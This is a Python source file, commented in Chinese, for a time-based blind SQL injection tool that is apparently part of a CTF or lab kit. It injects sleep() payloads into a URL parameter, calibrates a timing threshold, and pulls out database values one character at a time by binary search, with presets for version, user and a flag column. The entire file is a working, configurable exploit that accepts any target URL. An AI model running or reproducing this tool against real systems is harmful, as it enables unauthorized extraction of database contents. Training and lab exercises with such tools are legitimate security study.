#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from sqli_common import *
"""
时间盲注引擎 —— 页面什么差别都没有，只能靠"它慢不慢"来问是非题
------------------------------------------------------------------
和布尔盲注同一套二分逻辑，只把判据从"响应内容不同"换成"响应超过阈值"。
慢一倍的是真，正常快的是假。所以阈值必须校准过，别拍脑袋。
代价：一个字符 7 次提问、每次睡 1~2 秒；2.1 起支持多位置并发（--workers，默认 3），
     每个位置独立做二分，总耗时约降为串行的 1/workers，物理延迟仍是单字符的下界。
"""
import argparse, statistics, time, urllib.parse, threading
from concurrent.futures import ThreadPoolExecutor, as_completed

LO, HI = 32, 126

def build(url, key, orig, payload, comment, quote):
    u = urllib.parse.urlparse(url)
    qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
    qs[key] = [(orig or "1") + quote + " AND " + payload + comment]
    return u._replace(query=urllib.parse.urlencode(qs, doseq=True)).geturl()

class Timed:
    def __init__(self, a, hd):
        self.a, self.hd = a, hd
        self.u = urllib.parse.urlparse(a.url)
        qs = urllib.parse.parse_qs(self.u.query, keep_blank_values=True)
        self.key = a.param or (list(qs)[0] if qs else None)
        if not self.key:
            die("URL 没有参数，用 --param 指定")
        self.orig = a.base or (qs.get(self.key, ["1"])[0] if qs.get(self.key) else "1")
        self.req = 0
        self.base = 0.0
        self._req_lock = threading.Lock()
        # 小睡眠（<0.5s，常见于测试或极快靶场）下 Windows 调度抖动足以翻转单比特；
        # 这类目标强制串行，每次提问先取 3 次中位数；若 3 次结果落在阈值两侧
        # （典型是误码毛刺），再补 2 次取 5 次中位数，默认 1~2s 睡眠仍走单次快路径。
        import re as _re
        ns = _re.findall(r"[\d.]+", getattr(a, "sleep_text", "") or "")
        self.sleep_secs = float(ns[-1]) if ns else 1.0
        self.small_sleep = self.sleep_secs < 0.5

    def fire(self, payload):
        with self._req_lock:
            self.req += 1
        r = http(build(self.a.url, self.key, self.orig, payload, self.a.comment, self.a.quote),
                 headers=self.hd, timeout=self.a.timeout)
        return r.elapsed, r

    def calibrate(self):
        if self.a.threshold is not None:
            base, _ = self.fire("1=2 AND " + self.a.sleep_text)   # 假条件：不该睡
            self.base = base
            ok("阈值手工指定 %.2fs（假条件实测 %.3fs）" % (self.a.threshold, base))
            return
        info("自动校准：先量 3 次假条件（不该延迟）……")
        lat = []
        for _ in range(3):
            t, _ = self.fire("1=2 AND " + self.a.sleep_text)
            lat.append(t)
        self.base = statistics.mean(lat)
        mx = max(lat)
        # 阈值不能写死：先看 sleep 片段里写了几秒，取"基线 + 睡眠时长的一半"，
        # 再兜一个最小间隔，防止 sleep(0.2) 这种小值被网络抖动吞掉。
        import re as _re
        ns = _re.findall(r"[\d.]+", self.a.sleep_text or "")
        secs = float(ns[-1]) if ns else 1.0
        self.a.threshold = max(self.base + self.a.gap, self.base + secs * 0.5)
        ok("假条件延迟 %.3fs（最慢 %.3fs），阈值定为 %.2fs"
           % (self.base, mx, self.a.threshold))
        t, _ = self.fire("1=1 AND " + self.a.sleep_text)
        if t <= self.a.threshold:
            die("真条件也只用了 %.3fs，没超过阈值 %.2fs。sleep 没生效，先用 time_calibrate.py 校准"
                % (t, self.a.threshold))
        ok("真条件 %.3fs，判据成立" % t)

    def _elapsed(self, cond):
        t, _ = self.fire(cond + " AND " + self.a.sleep_text)
        return t

    def ask(self, cond):
        thr = self.a.threshold
        if self.small_sleep:
            # 取 3 次耗时的中位数：单次偶发调度毛刺（实测可达 0.3s）不改变判定；
            # 若 3 次出现跨界（min <= 阈值 < max）说明可能含毛刺，再补 2 次取 5 次中位数。
            samples = sorted([self._elapsed(cond), self._elapsed(cond), self._elapsed(cond)])
            if samples[0] > thr:
                return True
            if samples[-1] <= thr:
                return False
            samples.extend([self._elapsed(cond), self._elapsed(cond)])
            samples.sort()
            return samples[len(samples) // 2] > thr
        t, _ = self.fire(cond + " AND " + self.a.sleep_text)
        # 并发或 Windows 调度下，恰好落在阈值附近的采样最容易翻转：再确认一次；
        # 两次不一致时取三次多数，避免单次抖动把一个字符打错。
        margin = min(0.05, max(0.02, (thr - self.base) * 0.15))
        if abs(t - thr) <= margin:
            t2, _ = self.fire(cond + " AND " + self.a.sleep_text)
            first, second = t > thr, t2 > thr
            if first == second:
                return first
            t3, _ = self.fire(cond + " AND " + self.a.sleep_text)
            votes = [first, second, t3 > thr]
            return votes.count(True) >= 2
        return t > thr

    def length_of(self, sql):
        lo, hi = 0, self.a.max
        while lo < hi:
            mid = (lo + hi) // 2
            if self.ask("length(%s) > %d" % (sql, mid)):
                lo = mid + 1
            else:
                hi = mid
        return lo

    def char_at(self, sql, i):
        lo, hi = LO, HI
        while lo < hi:
            mid = (lo + hi) // 2
            if self.ask("substr(%s,%d,1) > %s" % (sql, i, self.q(chr(mid)))):
                lo = mid + 1
            else:
                hi = mid
        return chr(lo)

    def q(self, s):
        return "'" + s.replace("'", "''") + "'"


def preview_slots(slots):
    """进度条预览：未完成位置用占位符，并屏蔽花括号，避免中间态被 flag 正则误识别。"""
    return "".join(ch or "·" for ch in slots).replace("{", "｛").replace("}", "｝")

PRESETS = {
    "version":  "(SELECT version())",
    "database": "(SELECT database())",
    "user":     "(SELECT user())",
    "flag":     "(SELECT flag FROM users LIMIT 1)",
}


def main():
    ap = argparse.ArgumentParser(
        description="时间盲注引擎：用延迟做是非题，二分法逐字符取数据。",
        epilog="例：python 05_time/time_engine.py --url \"http://lab/vuln/time?id=1\" --param id --quote \"\" --sleep-text \"sleep(1)\" --sql \"(SELECT flag FROM users LIMIT 1)\"")
    ap.add_argument("--url", required=True, help="目标 URL（带参数）")
    ap.add_argument("--param", help="注入参数名，默认第一个参数")
    ap.add_argument("--sleep-text", default="sleep(1)", help="让数据库睡眠的片段，默认 sleep(1)；PG 用 pg_sleep(1)")
    ap.add_argument("--what", default="version",
                    choices=["version", "database", "user", "flag"],
                    help="想取什么（不用写 SQL）：版本 / 库名 / 用户 / flag")
    ap.add_argument("--sql", default="",
                    help="高级：自定义子查询，填了就以它为准（一般不用填）")
    ap.add_argument("--threshold", type=float, help="判定阈值秒数。不写就自动校准（推荐先跑 time_calibrate.py）")
    ap.add_argument("--gap", type=float, default=0.6, help="自动校准时，阈值比假条件延迟高多少秒，默认 0.6")
    ap.add_argument("--pos", type=int, default=1, help="从第几个字符开始，默认 1")
    ap.add_argument("--max", type=int, default=80, help="最大长度，默认 80")
    ap.add_argument("--len-only", action="store_true", help="只求长度")
    ap.add_argument("--quote", default="'", help="闭合引号，数字型传空字符串")
    ap.add_argument("--comment", default="-- -", help="注释符")
    ap.add_argument("--base", help="参数原始值")
    ap.add_argument("--header", action="append", help="附加请求头")
    ap.add_argument("--cookie", help="Cookie")
    ap.add_argument("--timeout", type=float, default=30, help="超时秒数，要比 sleep 长")
    ap.add_argument("--workers", type=int, default=3,
                    help="并发提取的字符位置数，范围 1-8，默认 3；1 为原来的串行模式")
    ap.add_argument("--json", action="store_true", help="输出 JSON")
    a = ap.parse_args()
    a.workers = max(1, min(8, int(a.workers or 3)))
    if not a.sql:
        a.sql = PRESETS[a.what]

    hd = {}
    for h in (a.header or []):
        if ":" in h:
            k, v = h.split(":", 1)
            hd[k.strip()] = v.strip()
    if a.cookie:
        hd["Cookie"] = a.cookie

    t = Timed(a, hd)
    if t.small_sleep and a.workers > 1:
        info("睡眠 %.2fs < 0.5s，计时抖动会盖过并发收益：自动改用串行 + 多数表决" % t.sleep_secs)
        a.workers = 1
    sql = a.sql.strip()
    if not sql.startswith("("):
        sql = "(" + sql + ")"

    info("目标 %s" % a.url)
    info("取值 %s" % sql)
    info("睡眠片段 %s · 并发 %d%s" % (a.sleep_text, a.workers, "（串行）" if a.workers == 1 else ""))
    t.calibrate()

    n = t.length_of(sql)
    ok("长度 = %d" % n)
    if n <= 0:
        die("长度是 0，子查询取回来是空的。检查表名/字段名")
    if a.len_only:
        if a.json:
            json_out({"url": a.url, "sql": sql, "length": n, "requests": t.req,
                      "workers": a.workers, "threshold": a.threshold})
        return

    start = max(1, a.pos)
    total = n - start + 1
    t0 = time.time()
    if a.workers <= 1 or total <= 1:
        out = []
        for i in range(start, n + 1):
            c = t.char_at(sql, i)
            out.append(c)
            el = time.time() - t0
            eta = el / max(1, i - start + 1) * (n - i)
            sys.stdout.write("\r    [%3d/%3d] %s   (剩约 %ds)"
                             % (i, n, preview_slots(out)[-36:], eta))
            sys.stdout.flush()
        print()
    else:
        slots = [""] * total
        done = 0
        with ThreadPoolExecutor(max_workers=a.workers) as pool:
            futs = {pool.submit(t.char_at, sql, i): i for i in range(start, n + 1)}
            try:
                for fut in as_completed(futs):
                    i = futs[fut]
                    slots[i - start] = fut.result()
                    done += 1
                    el = time.time() - t0
                    eta = el / max(1, done) * (total - done)
                    preview = preview_slots(slots)[-36:]
                    sys.stdout.write("\r    [%3d/%3d] %s   (剩约 %ds)"
                                     % (done, total, preview, eta))
                    sys.stdout.flush()
            except Exception:
                for f in futs:
                    f.cancel()
                raise
        print()
        out = slots

    val = "".join(out)
    if a.json:
        json_out({"url": a.url, "sql": sql, "length": n, "value": val,
                  "requests": t.req, "threshold": a.threshold, "workers": a.workers})
        return
    print()
    ok("结果（%d 字符，%d 次请求）：" % (len(val), t.req))
    print()
    print("    " + val)

if __name__ == "__main__":
    main()
